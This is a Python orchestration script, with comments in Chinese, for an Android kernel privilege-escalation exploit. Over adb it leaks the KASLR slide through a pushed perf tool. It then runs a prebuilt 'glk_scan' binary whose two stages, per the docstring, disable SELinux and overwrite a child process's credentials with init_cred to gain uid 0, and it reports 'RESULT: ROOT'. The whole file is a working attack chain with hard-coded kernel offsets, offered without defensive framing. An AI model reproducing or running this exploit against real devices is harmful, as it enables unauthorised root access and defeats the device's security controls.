#!/usr/bin/env python3
"""等设备启动 → 锚点测 slide → 一条龙 W1+W2（mode5）→ 验证子进程 uid=0。

用法: python run_w1w2.py [w1_slot] [w2_slot] [zt_base]

mode5 在同一个进程里先做 W1（多相位，命中即关 SELinux），再用同一个幽灵做
W2（perf tracepoint 泄漏子进程 task_struct，把 cred/real_cred 改成
init_cred）。宿主每 3 秒 sync + cat 设备侧日志，panic 不会丢页缓存。
"""
import os
import re
import subprocess
import sys
import time

ADB = ["adb"]
TMP = "/data/local/tmp"
KIMAGE = 0xFFFFFFC008000000
EL0_SYNC_RET = 0x128B8
HOST = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
PHASES = "0x30,0x20,0x10,0x00"


def sh(cmd, timeout=30):
    return subprocess.run(ADB + ["shell", cmd], capture_output=True, text=True,
                          timeout=timeout, errors="replace")


def wait_boot(timeout=300):
    subprocess.run(ADB + ["wait-for-device"], timeout=timeout)
    end = time.time() + timeout
    while time.time() < end:
        try:
            if sh("getprop sys.boot_completed", timeout=10).stdout.strip() == "1":
                return True
        except Exception:
            pass
        time.sleep(2)
    return False


def measure_slide():
    subprocess.run(ADB + ["push", os.path.join(HOST, "prebuilt", "perf_ip"), TMP + "/perf_ip"],
                   capture_output=True, timeout=60)
    sh("chmod 755 %s/perf_ip" % TMP, timeout=10)
    out = sh("cd %s && ./perf_ip 1 0 0 1" % TMP, timeout=60).stdout
    cands = {}
    for line in out.splitlines():
        if not line.startswith("raw "):
            continue
        for x in line.split("cc=")[-1].split(","):
            try:
                a = int(x, 16)
            except ValueError:
                continue
            if 0xFFFFFF8000000000 <= a < 0xFFFFFFFFFFFFFFFF:
                c = a - EL0_SYNC_RET
                if c & 0x1FFFFF == 0:
                    cands[c] = cands.get(c, 0) + 1
    if not cands:
        return None
    base, n = max(cands.items(), key=lambda kv: kv[1])
    return base - KIMAGE, base, n, sum(cands.values())


def run_mode5(slide, w1_slot, w2_slot, zt_base, tag, timeout):
    env = ("GLK_SLIDE=0x%x GLK_ZL_OFF=0x2d3a000 GLK_CARRIER=ptrace "
           "GLK_ZEROLOCK=1 GLK_MCAST=1 GLK_MCAST_SCAN=5 GLK_PHASE=%s "
           "GLK_W1_SLOT_BASE=%d GLK_SLOT_BASE=%d GLK_ZT_BASE=%d"
           % (slide, PHASES, w1_slot, w2_slot, zt_base))
    try:
        sh("cd %s && (%s timeout %d ./glk_scan --write1 > %s.log 2>&1 &); "
           "echo started" % (TMP, env, timeout, tag), timeout=20)
    except subprocess.TimeoutExpired:
        pass
    deadline = time.time() + timeout + 60
    last = ""
    while time.time() < deadline:
        try:
            r = sh("sync; cat %s/%s.log 2>/dev/null" % (TMP, tag), timeout=20)
            last = r.stdout
            if re.search(r"W2 SUCCESS|STUCK|never became root|"
                         r"tracepoint open failed|W1 failed", last):
                break
        except Exception:
            pass
        time.sleep(3)
    return last


def main():
    w1_slot = int(sys.argv[1], 0) if len(sys.argv) > 1 else 45
    w2_slot = int(sys.argv[2], 0) if len(sys.argv) > 2 else 40
    zt_base = int(sys.argv[3], 0) if len(sys.argv) > 3 else 3
    if not wait_boot():
        print("device did not boot")
        return 2
    info = measure_slide()
    if not info:
        print("slide measure failed")
        return 3
    slide, base, n, total = info
    print("slide=0x%x base=0x%016x anchor=%d/%d" % (slide, base, n, total))

    subprocess.run(ADB + ["push", os.path.join(HOST, "prebuilt", "glk_scan"),
                          TMP + "/glk_scan"], capture_output=True, timeout=60)
    sh("chmod 755 %s/glk_scan" % TMP, timeout=10)

    print("=== mode5 W1+W2 (w1_slot=%d w2_slot=%d zt=%d) ===" %
          (w1_slot, w2_slot, zt_base))
    out = run_mode5(slide, w1_slot, w2_slot, zt_base, "run5", 200)
    print(out)
    if "W2 SUCCESS" in out:
        print("RESULT: ROOT")
        return 0
    print("RESULT: failed")
    return 1


if __name__ == "__main__":
    sys.exit(main())
